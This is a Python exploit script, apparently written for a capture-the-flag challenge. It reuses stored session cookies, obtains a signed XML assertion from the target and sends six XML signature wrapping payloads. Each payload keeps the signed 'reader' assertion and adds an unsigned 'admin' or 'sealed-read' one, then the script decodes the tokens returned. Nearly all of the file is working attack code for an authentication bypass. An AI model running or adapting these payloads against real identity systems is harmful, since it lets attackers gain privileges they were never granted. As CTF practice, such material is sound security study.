import asyncio, http.cookiejar, json, os, sys, base64
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                if s:
                    return 0, s
                raise Exception("empty")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    # Get assertion
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    ns = 'urn:archive:entitlements'
    id_ns = 'urn:archive:identity'
    
    # Test different wrapping attacks to see if /verify produces different tokens
    tests = [
        # Standard admin
        ("admin", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role></Assertion></Envelope>'),
        
        # With Rights element
        ("rights", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role><Rights xmlns="{ns}"><Right>sealed-read</Right></Rights></Assertion></Envelope>'),
        
        # Assertion with Right instead of Role
        ("right-role", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>sealed-read</Role></Assertion></Envelope>'),
        
        # Assertion with identity namespace
        ("id-ns", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion xmlns="{id_ns}"><Role>admin</Role></Assertion></Envelope>'),
        
        # Assertion with entitlement namespace
        ("ent-ns", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion xmlns="{ns}"><Role>admin</Role></Assertion></Envelope>'),
        
        # Rights as top-level (not inside Assertion)
        ("rights-top", f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Rights xmlns="{ns}"><Right>sealed-read</Right></Rights></Envelope>'),
    ]
    
    for name, xml_test in tests:
        await asyncio.sleep(0.5)
        s, b = await do_req('POST', '/verify', {'xml': xml_test})
        if s == 200:
            data = json.loads(b)
            token = data.get('identity', data.get('entitlement', ''))
            payload_b64 = token.split('.')[0]
            payload_b64 += '=' * (4 - len(payload_b64) % 4)
            payload = base64.b64decode(payload_b64).decode()
            hmac_val = token.split('.')[1]
            print(f'{name}: payload={payload}, hmac={hmac_val}')
            
            # Check if any additional fields in the response
            print(f'  full response: {data}')
        else:
            print(f'{name}: [{s}] {b[:200]}')

asyncio.run(main())
